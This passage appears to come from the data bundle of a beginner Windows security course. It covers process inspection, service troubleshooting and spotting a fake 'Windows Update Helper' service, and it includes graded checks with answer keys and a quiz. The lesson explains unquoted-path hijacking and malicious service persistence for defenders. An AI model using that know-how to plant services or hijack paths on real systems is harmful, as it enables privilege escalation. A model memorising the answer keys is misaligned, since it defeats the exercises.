<th>Shows</th>
</tr>
</thead>
<tbody><tr>
<td><code>Get-Process</code></td>
<td>All processes</td>
</tr>
<tr>
<td><code>Get-Process browser</code></td>
<td>Only those with this name</td>
</tr>
<tr>
<td><code>Get-Process -Id 4112</code></td>
<td>The one with this number</td>
</tr>
<tr>
<td><code>Get-Process | Sort-Object CPU -Descending</code></td>
<td>Who has used the most processor time?</td>
</tr>
<tr>
<td><code>Get-Process -IncludeUserName</code></td>
<td>With the account. Administrator window only</td>
</tr>
<tr>
<td><code>tasklist /svc</code></td>
<td>The classic program, with the services inside each process</td>
</tr>
</tbody></table></div>
<div class="md-t"><table>
<thead>
<tr>
<th>Column</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>Handles</code></td>
<td>Open files, keys and other things</td>
</tr>
<tr>
<td><code>NPM</code>, <code>PM</code></td>
<td>Memory that the program has asked for</td>
</tr>
<tr>
<td><code>WS</code></td>
<td><strong>Working set</strong>: memory in use right now</td>
</tr>
<tr>
<td><code>CPU(s)</code></td>
<td>Seconds of processor time since the start</td>
</tr>
<tr>
<td><code>Id</code></td>
<td>The process number, also called PID</td>
</tr>
<tr>
<td><code>SI</code></td>
<td>Session. 0 is for services, 1 and more for people</td>
</tr>
</tbody></table></div>
<p>In a normal window, much is empty: Windows shows path and maker only for your own processes. A window with administrator rights sees more.</p>
<h2 id="s-the-normal-family">The normal family</h2>
<p>Defenders know these by heart, because an attacker likes to use the same names.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Process</th>
<th>Started by</th>
<th>Runs from</th>
<th>How many</th>
</tr>
</thead>
<tbody><tr>
<td><code>System</code></td>
<td>nobody</td>
<td>no file</td>
<td>1, always number 4</td>
</tr>
<tr>
<td><code>smss.exe</code></td>
<td>System</td>
<td>System32</td>
<td>1</td>
</tr>
<tr>
<td><code>csrss.exe</code></td>
<td>smss.exe, which has ended</td>
<td>System32</td>
<td>2 or more</td>
</tr>
<tr>
<td><code>wininit.exe</code></td>
<td>smss.exe</td>
<td>System32</td>
<td>1</td>
</tr>
<tr>
<td><code>services.exe</code></td>
<td>wininit.exe</td>
<td>System32</td>
<td>1</td>
</tr>
<tr>
<td><code>lsass.exe</code></td>
<td>wininit.exe</td>
<td>System32</td>
<td>1. Checks passwords</td>
</tr>
<tr>
<td><code>svchost.exe</code></td>
<td>services.exe</td>
<td>System32</td>
<td>Many</td>
</tr>
<tr>
<td><code>explorer.exe</code></td>
<td>userinit.exe, which has ended</td>
<td><code>C:\\Windows</code></td>
<td>1 for each person</td>
</tr>
</tbody></table></div>
<p><strong>svchost.exe</strong> is a host. Many Windows services are not programs but libraries, and svchost runs them in groups. <code>-k netsvcs</code> in its command line is the name of the group.</p>
<h2 id="s-who-are-you-really">Who are you really?</h2>
<p>A name proves nothing. Five questions unmask an impostor:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Question</th>
<th>Command</th>
</tr>
</thead>
<tbody><tr>
<td>Where does the file live?</td>
<td><code>(Get-Process -Id 5148).Path</code></td>
</tr>
<tr>
<td>Who started it?</td>
<td><code>Get-CimInstance Win32_Process -Filter &quot;ProcessId=5148&quot;</code>, look at ParentProcessId</td>
</tr>
<tr>
<td>With which command line?</td>
<td>the same command, <code>.CommandLine</code></td>
</tr>
<tr>
<td>Is it signed?</td>
<td><code>Get-AuthenticodeSignature path</code></td>
</tr>
<tr>
<td>Whom does it talk to?</td>
<td><code>Get-NetTCPConnection -OwningProcess 5148</code></td>
</tr>
</tbody></table></div>
<p>Typical tricks: a real name in the wrong folder, a similar name (<code>scvhost.exe</code>, <code>lsasss.exe</code>), or a real Windows program with a strange command line.</p>
<p>An office program that starts PowerShell, cmd or an unknown program is one of the loudest alarms there is. It usually means that a document ran a <strong>macro</strong>, a small program inside the document.</p>
<h2 id="s-the-task-manager">The Task Manager</h2>
<p>Press Ctrl+Shift+Esc on a real computer. It shows processes, performance and the programs that start by themselves. The view as a tree shows who started whom. Right-click a process for its details and the folder of its file.</p>
<h2 id="s-end-a-program">End a program</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>Stop-Process -Name tidetable</code></td>
<td>Ends all with this name</td>
</tr>
<tr>
<td><code>Stop-Process -Id 5148</code></td>
<td>Ends exactly this one</td>
</tr>
<tr>
<td><code>... -Force</code></td>
<td>Does not ask, also for processes of others</td>
</tr>
<tr>
<td><code>... -WhatIf</code></td>
<td>Only says what would happen</td>
</tr>
<tr>
<td><code>taskkill /im name.exe /f /t</code></td>
<td>The classic program, <code>/t</code> with all children</td>
</tr>
</tbody></table></div>
<p>There is no friendly way as with Linux signals: the program ends at once, and unsaved work is lost. <strong>By name is dangerous</strong> when the name also belongs to Windows. Use the number.</p>
<p>If a critical process such as <code>csrss</code> or <code>lsass</code> ends, Windows stops with a blue screen.</p>
<h2 id="s-start-a-program">Start a program</h2>
<pre><code>notepad notes.txt
Start-Process notepad notes.txt
Start-Process powershell -Verb RunAs
&amp; &quot;C:\\Program Files\\DocWriter\\docwriter.exe&quot;
</code></pre>
<p><code>-Verb RunAs</code> asks for administrator rights. A path with spaces needs quotes and the sign <code>&amp;</code> in front, which means &quot;run this&quot;.</p>
<h2 id="s-if-you-find-a-real-one">If you find a real one</h2>
<ol>
<li>Write down path, parent, command line, hash, connections and time.</li>
<li>Take the computer off the network. Leave it switched on.</li>
<li>Tell the security team.</li>
<li>Only then end processes and remove files, if you have been told to.</li>
</ol>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-process" target="_blank" rel="noopener noreferrer">Get-Process</a></li>
<li><a href="https://attack.mitre.org/techniques/T1036/005/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK: Match Legitimate Name or Location</a></li>
<li><a href="https://csrc.nist.gov/pubs/sp/800/61/r3/final" target="_blank" rel="noopener noreferrer">NIST SP 800-61, incident response</a></li>
</ul>
`,module:"04-windows-101",rabbits:[{id:"bluescreen",title:"A poem on blue",story:"The text of the first blue screen of Windows was written by Steve Ballmer, then a manager. He did not like the old text, so the developers told him to write a better one. Decades later he said that this was the only code he was proud of.",clue:"Ask `Get-Help` about the most famous screen of Windows, by its colour.",when:"tried(/blue ?screen|bsod/i)",link:["The blue screen of death","https://en.wikipedia.org/wiki/Blue_screen_of_death"],clueHtml:"Ask <code>Get-Help</code> about the most famous screen of Windows, by its colour."},{id:"idleproc",title:"The hardest working process",story:"People have written to support because System Idle Process uses 99% of the processor, and asked how to remove it. It is the time in which the computer has nothing to do. Ending it would mean that there is no time off.",clue:"Try to end the laziest process on the computer, number 0.",when:"tried(/^(stop-process|kill|spps|taskkill)\\b.*(\\bidle\\b|(-id|\\/pid)?\\s0\\b)/i)",link:["System Idle Process","https://en.wikipedia.org/wiki/System_Idle_Process"],clueHtml:"Try to end the laziest process on the computer, number 0."},{id:"sandworm",title:"The document that switched off the light",story:"On 23 December 2015, a quarter of a million people in Ukraine sat in the dark. It began months before, with a mail and an office document. Somebody opened it and clicked on Enable Content.",clue:"Find the document that started it all, in Downloads, and look at its stream.",when:"tried(/invoice-7731/i)",link:["The attack on the power grid","https://en.wikipedia.org/wiki/2015_Ukraine_power_grid_hack"],clueHtml:"Find the document that started it all, in Downloads, and look at its stream."}]},{schema_version:1,id:"05-services",title:"Services, the invisible workers",summary:"Repair a service that does not start, stop what nobody needs, and find the one that was installed for the wrong reasons.",track:"core",difficulty:"beginner",estimated_minutes:45,tags:["windows","services","powershell"],objectives:["Start stop and configure services","Find out why a service does not start","Judge a service by its path account and start type","Remove a service cleanly"],standards:{mitre_attack:["T1543.003","T1489","T1569.002","T1574.009"],cwe:["CWE-428"],nist:["SP 800-123"]},lesson:"lesson.md",desktop:{machine:"win",term:"psadmin",apps:["psadmin","powershell","services","eventvwr","files","guide"],open:["powershell"],files:[{path:"C:\\Program Files\\Harbourline\\GateCam\\gatecam.exe",exe:71,pub:"Harbourline IT",age:90},{path:"C:\\Program Files\\Harbourline\\GateCam\\gatecam.old",content:`[camera]
address=10.20.9.14
port=8554
`,age:90},{path:"C:\\ProgramData\\WinUpd\\updhelper.exe",exe:93,strings:["SHELLSCHOOL lab sample, harmless"],age:2}],services:[{name:"GateCam",disp:"Gate Camera Recorder",path:'"C:\\Program Files\\Harbourline\\GateCam\\gatecam.exe" -service',start:"Automatic",status:"Stopped",acct:"LocalSystem",pub:"Harbourline IT",desc:"Records the cameras of the north gate. Reads its settings from gatecam.ini.",fail:"The system cannot find the file specified: C:\\Program Files\\Harbourline\\GateCam\\gatecam.ini",needs:"/C/Program Files/Harbourline/GateCam/gatecam.ini"},{name:"TideKiosk",disp:"Tide Kiosk Helper",path:"C:\\Program Files\\Tide Kiosk\\helper.exe",start:"Manual",status:"Stopped",acct:"LocalSystem",desc:"Helper for the kiosk in the lobby."},{name:"WinUpdHelper",disp:"Windows Update Helper",path:"C:\\ProgramData\\WinUpd\\updhelper.exe -k",start:"Automatic",status:"Running",since:"2d",acct:"LocalSystem",desc:""}],events:[{log:"System",id:7e3,prov:"Service Control Manager",lvl:2,at:"2h",msg:`The Gate Camera Recorder service failed to start due to the following error:
The system cannot find the file specified: C:\\Program Files\\Harbourline\\GateCam\\gatecam.ini`},{log:"System",id:7045,prov:"Service Control Manager",lvl:4,at:"2d",data:{ServiceName:"Windows Update Helper",ServiceFileName:"C:\\ProgramData\\WinUpd\\updhelper.exe -k",ServiceType:"user mode service",StartType:"auto start",AccountName:"LocalSystem"}}]},checks:[{id:"st",title:"Is the printer service `Spooler` running? Show it",type:"simulated_state",condition:"typed(/^(get-service|gsv)\\b.*spooler/i) || typed(/^sc(\\.exe)? query.*spooler/i)",see:{t:"Control them",id:"s-control-them"},near:[{k:"cmd",re:"^get-service\\s*$",fl:"i",html:"That is the whole list. Add the name: <code>Get-Service Spooler</code>."}],hints:["The noun is <code>Service</code>. You only want to look, so the verb is <code>Get</code>.","Type <code>Get-Service Spooler</code>."],learnHtml:"A <strong>service</strong> works in the background, without a window. The <strong>Print Spooler</strong> collects everything that is sent to a printer. When printing does not work, this is the first place to look.",answer:{cmds:["[powershell] Get-Service Spooler"]},titleHtml:"Is the printer service <code>Spooler</code> running? Show it"},{id:"denied",title:"Try to restart it in your normal window, and read the error",type:"simulated_state",condition:"tried(/^restart-service.*spooler/i) && pserror ~ /CouldNotStop/ || svc-restarted == Spooler",see:{t:"Control them",id:"s-control-them"},near:[{k:"cmd",re:"^(stop|start)-service.*spooler",fl:"i",html:"Nearly. Use <code>Restart-Service Spooler</code>, it stops and starts in one step."}],hints:["Use the blue window that is already open, and the verb <code>Restart</code>.","In the normal window, type <code>Restart-Service Spooler</code>. It fails, and that is the point."],learnHtml:"Everybody may look at services, but only administrators may change them. Mary is an administrator, and still her normal window is not allowed to. Windows gives the full rights only to a window that asked for them.",answer:{cmds:["[powershell] Restart-Service Spooler"]},titleHtml:"Try to restart it in your normal window, and read the error"},{id:"rest",title:"Restart it with administrator rights",detail:"Open **PowerShell (Admin)** and answer Yes.",type:"simulated_state",condition:"svc-restarted == Spooler",see:{t:"Control them",id:"s-control-them"},near:[{k:"if",cond:"uac-no",html:"You answered No. Open the window again, and answer Yes this time."}],hints:["Open PowerShell (Admin) from the desktop, and answer Yes.","In the new window, type <code>Restart-Service Spooler</code>."],learnHtml:"Now the right way. <strong>PowerShell (Admin)</strong> asks for permission first. That question is called User Account Control. It stops programs from taking administrator rights in secret.",answer:{cmds:["[psadmin] Restart-Service Spooler"]},titleHtml:"Restart it with administrator rights",detailHtml:"Open <strong>PowerShell (Admin)</strong> and answer Yes."},{id:"broken",title:"One service should start by itself, but does not run. Which one?",detail:"Look for `Automatic` and `Stopped`. BITS starts later on purpose.",type:"answer_submitted",prompt:"Short name",accept:["gatecam","gate camera recorder"],see:{t:"It does not start",id:"s-it-does-not-start"},near:[{k:"ans",v:"bits",html:"That one starts later, when there is something to transfer. The other one has a problem."},{k:"ans",v:"remoteregistry",html:"That one is disabled on purpose. Look for start type Automatic."},{k:"ans",v:"tidekiosk",html:"That one is set to Manual. Look for Automatic and Stopped."}],hints:["You need two properties: <code>StartType</code> and <code>Status</code>.","<code>Get-Service | Where-Object { $_.StartType -eq &#39;Automatic&#39; -and $_.Status -eq &#39;Stopped&#39; }</code>","Two are left. BITS is a delayed start and waits for work. The other one is <strong>GateCam</strong>."],learnHtml:"A service with the start type Automatic should be running. If it is stopped, something went wrong. Two conditions together find it.",answer:{v:"gatecam"},titleHtml:"One service should start by itself, but does not run. Which one?",detailHtml:"Look for <code>Automatic</code> and <code>Stopped</code>. BITS starts later on purpose."},{id:"why",title:"Why does it not start? Which file is missing?",type:"answer_submitted",prompt:"File name",accept:["gatecam.ini","C:\\Program Files\\Harbourline\\GateCam\\gatecam.ini"],see:{t:"It does not start",id:"s-it-does-not-start"},near:[{k:"ans",v:"gatecam.exe",html:"The program is there. Read the event to the end: another file is missing."},{k:"ans",v:"gatecam.old",html:"That is the file that exists. Which one does the service look for?"},{k:"cmd",re:"^start-service gatecam",fl:"i",html:"It fails, but does not say why. The reason is in the System log, event 7000."}],hints:["You can search the log for an event number: <code>Get-WinEvent -FilterHashtable @{LogName=&#39;System&#39;; Id=7000}</code>.","Add <code>-MaxEvents 1 | Format-List</code> to read the whole message.","It cannot find <strong>gatecam.ini</strong>, the file with its settings."],learnHtml:"<code>Start-Service</code> only says that it did not work. The reason stands in the <strong>System</strong> log. The Service Control Manager writes event 7000 when a service fails to start.",answer:{v:"gatecam.ini"},titleHtml:"Why does it not start? Which file is missing?"},{id:"fix",title:"Somebody renamed that file. Repair it and start the service",type:"simulated_state",condition:"svc(GateCam, Running)",see:{t:"It does not start",id:"s-it-does-not-start"},near:[{k:"if",cond:"wexists(C:\\Program Files\\Harbourline\\GateCam\\gatecam.ini) && svc(GateCam, Stopped)",html:"The file is back. Now start the service: <code>Start-Service GateCam</code>."},{k:"cmd",re:"^cd c:\\\\program files",fl:"i",html:"A path with a space needs quotes: <code>cd &quot;C:\\Program Files\\Harbourline\\GateCam&quot;</code>."}],hints:["Look into the folder: <code>Get-ChildItem &quot;C:\\Program Files\\Harbourline\\GateCam&quot;</code>.","<code>Rename-Item</code> gives <code>gatecam.old</code> its real name back. Then <code>Start-Service GateCam</code>.","<code>Rename-Item &quot;C:\\Program Files\\Harbourline\\GateCam\\gatecam.old&quot; gatecam.ini</code>, then <code>Start-Service GateCam</code>. The quotes are needed because of the space."],learnHtml:"Look into the folder. The settings are still there, but under another name. Perhaps somebody wanted to &quot;clean up&quot;. <code>C:\\Program Files</code> is protected, so you need the administrator window.",answer:{cmds:['[psadmin] Rename-Item "C:\\Program Files\\Harbourline\\GateCam\\gatecam.old" gatecam.ini',"[psadmin] Start-Service GateCam"]},titleHtml:"Somebody renamed that file. Repair it and start the service"},{id:"rec",title:"Make sure that Windows restarts `GateCam` by itself when it crashes",detail:"In the window **Services**: Properties, Recovery. Or with `sc.exe failure`.",type:"simulated_state",condition:"svc-recover == GateCam",see:{t:"It does not start",id:"s-it-does-not-start"},near:[{k:"cmd",re:"^sc failure",fl:"i",html:"In PowerShell, <code>sc</code> means Set-Content. Write <code>sc.exe</code>."}],hints:["Open <strong>Services</strong>, double-click Gate Camera Recorder, and go to Recovery.","Choose &quot;Restart the service&quot; and press OK. With the command line it is <code>sc.exe failure</code>.","<code>sc.exe failure GateCam reset= 86400 actions= restart/60000</code> in the administrator window. Mind the spaces after the equals signs."],learnHtml:"Services crash. Windows can start them again by itself, but you have to say so. In the window Services, this is on the page Recovery.",answer:{cmds:["[psadmin] sc.exe failure GateCam reset= 86400 actions= restart/60000"]},titleHtml:"Make sure that Windows restarts <code>GateCam</code> by itself when it crashes",detailHtml:"In the window <strong>Services</strong>: Properties, Recovery. Or with <code>sc.exe failure</code>."},{id:"dep",title:"Which service depends on the Remote Procedure Call service `RpcSs`? Name the one that prints",type:"answer_submitted",prompt:"Short name",accept:["spooler","print spooler"],see:{t:"Control them",id:"s-control-them"},near:[{k:"ans",v:"rpcss",html:"That is the one they all depend on. Who depends on it?"}],hints:["<code>Get-Service</code> has a parameter for this: <code>-DependentServices</code>.","<code>Get-Service RpcSs -DependentServices</code>. Which one has to do with printers?","It is <strong>Spooler</strong>."],learnHtml:"Services need each other. Before you stop one, look at who depends on it. <code>RpcSs</code> is the extreme case: without it, nearly nothing works.",answer:{v:"spooler"},titleHtml:"Which service depends on the Remote Procedure Call service <code>RpcSs</code>? Name the one that prints"},{id:"dis",title:"Nobody needs `RemoteRegistry`, and `TideKiosk` is no longer used. Disable `TideKiosk`",type:"simulated_state",condition:"svc(TideKiosk, Disabled)",see:{t:"Fewer is safer",id:"s-fewer-is-safer"},near:[{k:"cmd",re:"^stop-service tidekiosk",fl:"i",html:"It is already stopped, but could be started again. Change its start type."}],hints:["<code>Set-Service</code> changes the start type.","In the administrator window: <code>Set-Service TideKiosk -StartupType Disabled</code>."],learnHtml:"Every running service is a door that could have a weakness. The kiosk in the lobby was removed last year, its helper was forgotten. <strong>Disabled</strong> means: nobody can start it any more, not even by hand.",answer:{cmds:["[psadmin] Set-Service TideKiosk -StartupType Disabled"]},titleHtml:"Nobody needs <code>RemoteRegistry</code>, and <code>TideKiosk</code> is no longer used. Disable <code>TideKiosk</code>"},{id:"odd",title:"One running service pretends to belong to Windows. In which folder is its program?",type:"answer_submitted",prompt:"Folder",accept:["C:\\ProgramData\\WinUpd","C:\\ProgramData\\WinUpd\\","C:\\ProgramData\\WinUpd\\updhelper.exe"],see:{t:"The rest of the story",id:"s-the-rest-of-the-story"},near:[{k:"ans",v:"c:\\programdata",html:"One folder deeper. Look at the whole path."},{k:"ans",v:"winupdhelper",html:"That is the name of the service. In which folder is its program?"}],hints:["<code>Get-Service</code> does not show the path. <code>Get-CimInstance Win32_Service</code> does.","<code>Get-CimInstance Win32_Service | Select-Object Name, PathName</code>. Read the paths, not the names.","&quot;Windows Update Helper&quot; lives in <strong>C:\\ProgramData\\WinUpd</strong>. The real one is called wuauserv."],learnHtml:"Now look at the programs behind the services. Real Windows services run from <code>C:\\Windows\\System32</code>, and installed ones from <code>C:\\Program Files</code>. Which one lives somewhere else?",answer:{v:"C:\\ProgramData\\WinUpd"},titleHtml:"One running service pretends to belong to Windows. In which folder is its program?"},{id:"when",title:"How many days ago was it installed? The System log knows, event 7045",type:"answer_submitted",prompt:"Days",accept:["2","two","2 days"],see:{t:"Services and attackers",id:"s-services-and-attackers"},near:[],hints:["<code>Get-WinEvent -FilterHashtable @{LogName=&#39;System&#39;; Id=7045}</code> shows when it happened.","Compare the date with today, 18 November 2026.","It was installed <strong>2</strong> days ago. What else happened in that hour? That would be your next question."],learnHtml:"Windows writes down each new service: <strong>event 7045</strong> in the System log, with the name, the program and the account. It is one of the most useful events for defenders.",answer:{v:"2"},titleHtml:"How many days ago was it installed? The System log knows, event 7045"},{id:"gone",title:"Stop this service and remove it",type:"simulated_state",condition:"svc(WinUpdHelper, gone)",see:{t:"Remove one",id:"s-remove-one"},near:[{k:"if",cond:"svc(WinUpdHelper, Stopped)",html:"Stopped. It would come back after a restart. Now delete it: <code>sc.exe delete WinUpdHelper</code>."},{k:"cmd",re:"^remove-service",fl:"i",html:"That command only exists in PowerShell 6 and newer. Here you need <code>sc.exe delete WinUpdHelper</code>."},{k:"cmd",re:"^sc delete",fl:"i",html:"<code>sc</code> means Set-Content here. Write <code>sc.exe delete WinUpdHelper</code>."}],hints:["<code>Stop-Service</code>, then <code>sc.exe delete</code>.","In the administrator window: <code>Stop-Service WinUpdHelper</code>, then <code>sc.exe delete WinUpdHelper</code>."],learnHtml:"First stop it, then delete the entry. Windows PowerShell 5.1 has no command for deleting, so the classic program has to help. The file stays on the disk. In a real case, you would keep it as evidence.",answer:{cmds:["[psadmin] Stop-Service WinUpdHelper","[psadmin] sc.exe delete WinUpdHelper"]},titleHtml:"Stop this service and remove it"}],flags:[],quiz:[{id:"q1",prompt:"What is special about a service?",options:["It is always from Microsoft","It runs only once","It runs in the background, even when nobody is signed in","It has a window"],correct:2,explanation:"Services start with the computer, before anybody signs in. That is why attackers like them.",promptHtml:"What is special about a service?",optionsHtml:["It is always from Microsoft","It runs only once","It runs in the background, even when nobody is signed in","It has a window"],explHtml:"Services start with the computer, before anybody signs in. That is why attackers like them."},{id:"q2",prompt:"Which account has the most power on the local computer?",options:["Guest","LocalSystem","LocalService","NetworkService"],correct:1,explanation:"LocalSystem may do nearly everything. A service with a weakness and this account means: the whole computer.",promptHtml:"Which account has the most power on the local computer?",optionsHtml:["Guest","LocalSystem","LocalService","NetworkService"],explHtml:"LocalSystem may do nearly everything. A service with a weakness and this account means: the whole computer."},{id:"q3",prompt:"A service runs `C:\\Program Files\\Tide Kiosk\\helper.exe`, without quotes. Why is that a risk?",options:["Windows first tries `C:\\Program.exe`, then `C:\\Program Files\\Tide.exe`","It is slower","The service cannot start","The path is too long"],correct:0,explanation:"Whoever may write one of those files gets the rights of the service. The solution: quotes around the path.",promptHtml:"A service runs <code>C:\\Program Files\\Tide Kiosk\\helper.exe</code>, without quotes. Why is that a risk?",optionsHtml:["Windows first tries <code>C:\\Program.exe</code>, then <code>C:\\Program Files\\Tide.exe</code>","It is slower","The service cannot start","The path is too long"],explHtml:"Whoever may write one of those files gets the rights of the service. The solution: quotes around the path."},{id:"q4",prompt:"What is the difference between `Manual` and `Disabled`?",options:["None","Manual can still be started, Disabled cannot","Disabled is only for administrators","Manual starts with the computer"],correct:1,explanation:"Many Windows services are set to Manual and start when they are needed. Disabled forbids it.",promptHtml:"What is the difference between <code>Manual</code> and <code>Disabled</code>?",optionsHtml:["None","Manual can still be started, Disabled cannot","Disabled is only for administrators","Manual starts with the computer"],explHtml:"Many Windows services are set to Manual and start when they are needed. Disabled forbids it."},{id:"q5",prompt:"Why do you type `sc.exe` and not `sc` in PowerShell?",options:["`.exe` is always needed","`sc` is an alias of `Set-Content` there","Because of the colours","`sc` is forbidden"],correct:1,explanation:"In Windows PowerShell 5.1, `sc` would write text into a file called query. With `.exe` it is clear.",promptHtml:"Why do you type <code>sc.exe</code> and not <code>sc</code> in PowerShell?",optionsHtml:["<code>.exe</code> is always needed","<code>sc</code> is an alias of <code>Set-Content</code> there","Because of the colours","<code>sc</code> is forbidden"],explHtml:"In Windows PowerShell 5.1, <code>sc</code> would write text into a file called query. With <code>.exe</code> it is clear."}],groups:[{title:"Two kinds of rights",checks:["st","denied","rest"]},{title:"Repair",checks:["broken","why","fix","rec"]},{title:"Clean up",checks:["dep","dis","odd","when","gone"]}],walk:`<ol>
<li><code>Get-Service Spooler</code></li>
<li>Normal window: <code>Restart-Service Spooler</code> fails</li>
<li>PowerShell (Admin): <code>Restart-Service Spooler</code></li>
<li><code>Get-Service | Where-Object { $_.StartType -eq &#39;Automatic&#39; -and $_.Status -eq &#39;Stopped&#39; }</code>: GateCam</li>
<li><code>Get-WinEvent -FilterHashtable @{LogName=&#39;System&#39;; Id=7000} -MaxEvents 1 | Format-List</code>: gatecam.ini</li>
<li><code>Rename-Item &quot;C:\\Program Files\\Harbourline\\GateCam\\gatecam.old&quot; gatecam.ini</code>, <code>Start-Service GateCam</code></li>
<li><code>sc.exe failure GateCam reset= 86400 actions= restart/60000</code></li>
<li><code>Get-Service RpcSs -DependentServices</code>: Spooler</li>
<li><code>Set-Service TideKiosk -StartupType Disabled</code></li>
<li><code>Get-CimInstance Win32_Service | Select-Object Name, PathName</code>: WinUpdHelper</li>
<li><code>Get-WinEvent -FilterHashtable @{LogName=&#39;System&#39;; Id=7045}</code>: two days ago</li>
<li><code>Stop-Service WinUpdHelper</code>, <code>sc.exe delete WinUpdHelper</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>What a service is, and how to control it</li>
<li>How to find out why one does not start</li>
<li>How to judge a service that you do not know</li>
<li>Why services matter to attackers</li>
</ul>
<h2 id="s-what-is-a-service">What is a service?</h2>
<p>A <strong>service</strong> is a program that runs in the background. It has no window and starts with the computer, before anybody signs in. The printer queue, Windows Update, the firewall and most agents are services. On Linux they are called daemons.</p>
<p>The <strong>Service Control Manager</strong>, <code>services.exe</code>, starts and watches them.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Start type</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td>Automatic</td>
<td>Starts with the computer</td>
</tr>
<tr>
<td>Automatic (Delayed Start)</td>
<td>Starts about two minutes later, so that the start is faster</td>
</tr>
<tr>
<td>Manual</td>
<td>Starts when a person or a program asks for it</td>
</tr>
<tr>
<td>Disabled</td>
<td>Cannot be started</td>
</tr>
</tbody></table></div>
<h2 id="s-control-them">Control them</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>Get-Service</code></td>
<td>Lists all</td>
</tr>
<tr>
<td><code>Get-Service Spooler | Format-List *</code></td>
<td>Everything about one</td>
</tr>
<tr>
<td><code>Start-Service</code>, <code>Stop-Service</code>, <code>Restart-Service</code></td>
<td>As the names say</td>
</tr>
<tr>
<td><code>Set-Service Name -StartupType Disabled</code></td>
<td>Changes the start type</td>
</tr>
<tr>
<td><code>Get-Service RpcSs -DependentServices</code></td>
<td>Which ones need it?</td>
</tr>
</tbody></table></div>
<p>Looking is free for everybody. Changing needs an <strong>administrator window</strong>. Without it you read: &quot;Cannot open Spooler service on computer &#39;.&#39;.&quot; The dot is this computer.</p>
<p>A service has a short name (<code>Spooler</code>) and a display name (<code>Print Spooler</code>). Commands use the short one.</p>
<p>The window <strong>Services</strong> (<code>services.msc</code>) does the same with the mouse.</p>
<h2 id="s-the-rest-of-the-story">The rest of the story</h2>
<p>PowerShell does not show the program behind a service. Two other ways do:</p>
<pre><code>Get-CimInstance Win32_Service -Filter &quot;Name=&#39;Spooler&#39;&quot; | Format-List *
sc.exe qc Spooler
</code></pre>
<p>In PowerShell, write <code>sc.exe</code>, because <code>sc</code> alone means <code>Set-Content</code>.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Property</th>
<th>Tells you</th>
</tr>
</thead>
<tbody><tr>
<td><code>PathName</code></td>
<td>Which program, with which options</td>
</tr>
<tr>
<td><code>StartName</code></td>
<td>As which account</td>
</tr>
<tr>
<td><code>ProcessId</code></td>
<td>Which process it is right now</td>
</tr>
</tbody></table></div>
<div class="md-t"><table>
<thead>
<tr>
<th>Account</th>
<th>Rights</th>
</tr>
</thead>
<tbody><tr>
<td>LocalSystem</td>
<td>Nearly everything on this computer</td>
</tr>
<tr>
<td>NetworkService, LocalService</td>
<td>Few. Good for services that talk to the network</td>
</tr>
<tr>
<td>A user account</td>
<td>Those of the account. Its password is stored</td>
</tr>
</tbody></table></div>
<h2 id="s-it-does-not-start">It does not start</h2>
<ol>
<li><code>Get-Service</code> shows Automatic, but Stopped.</li>
<li><code>Start-Service Name</code> fails with a short message.</li>
<li>The reason is in the <strong>System</strong> log: event 7000, from the Service Control Manager.</li>
</ol>
<pre><code>Get-WinEvent -FilterHashtable @{LogName=&#39;System&#39;; Id=7000} -MaxEvents 3 | Format-List
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Event</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td>7000, 7009</td>
<td>A service did not start</td>
</tr>
<tr>
<td>7031, 7034</td>
<td>A service ended unexpectedly</td>
</tr>
<tr>
<td>7036</td>
<td>A service started or stopped</td>
</tr>
<tr>
<td>7040</td>
<td>The start type was changed</td>
</tr>
<tr>
<td>7045</td>
<td>A <strong>new service</strong> was installed</td>
</tr>
</tbody></table></div>
<p>On the page Recovery you decide what happens after a crash. With the command line:</p>
<pre><code>sc.exe failure GateCam reset= 86400 actions= restart/60000
</code></pre>
<p>The space after <code>=</code> is needed.</p>
<h2 id="s-fewer-is-safer">Fewer is safer</h2>
<p>Each running service can have weaknesses. The Print Spooler is an example: in 2021 a hole in it, called PrintNightmare, let attackers take over whole networks. A server that does not print does not need it. Disable what nobody uses, but look first at who depends on it.</p>
<p><code>RemoteRegistry</code> is disabled here, and that is right: it lets others read and change the registry over the network.</p>
<h2 id="s-services-and-attackers">Services and attackers</h2>
<p>A new service is a wish come true for an attacker: it starts by itself, survives a restart, and runs as SYSTEM. So look closely when you see</p>
<ul>
<li>a path outside of <code>C:\\Windows</code> and <code>C:\\Program Files</code>, for example in <code>ProgramData</code>, <code>Users</code> or <code>Temp</code></li>
<li>a name that sounds like Windows, without a description</li>
<li>a program without a signature</li>
<li>event 7045 at a strange hour</li>
</ul>
<p><strong>Unquoted paths</strong> are another classic. If the path has spaces and no quotes, Windows tries several files:</p>
<pre><code>C:\\Program Files\\Tide Kiosk\\helper.exe
   1. C:\\Program.exe
   2. C:\\Program Files\\Tide.exe
   3. C:\\Program Files\\Tide Kiosk\\helper.exe
</code></pre>
<p>Whoever may create number 1 or 2 gets the rights of the service. Quotes solve it.</p>
<h2 id="s-remove-one">Remove one</h2>
<pre><code>Stop-Service WinUpdHelper
sc.exe delete WinUpdHelper
</code></pre>
<p>Windows PowerShell 5.1 has no <code>Remove-Service</code>. The file stays. Keep a copy as evidence before you delete it.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://learn.microsoft.com/en-us/windows/win32/services/about-services" target="_blank" rel="noopener noreferrer">Services in Windows</a></li>
<li><a href="https://attack.mitre.org/techniques/T1543/003/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK: Windows Service</a></li>
<li><a href="https://cwe.mitre.org/data/definitions/428.html" target="_blank" rel="noopener noreferrer">CWE-428: Unquoted Search Path</a></li>
</ul>
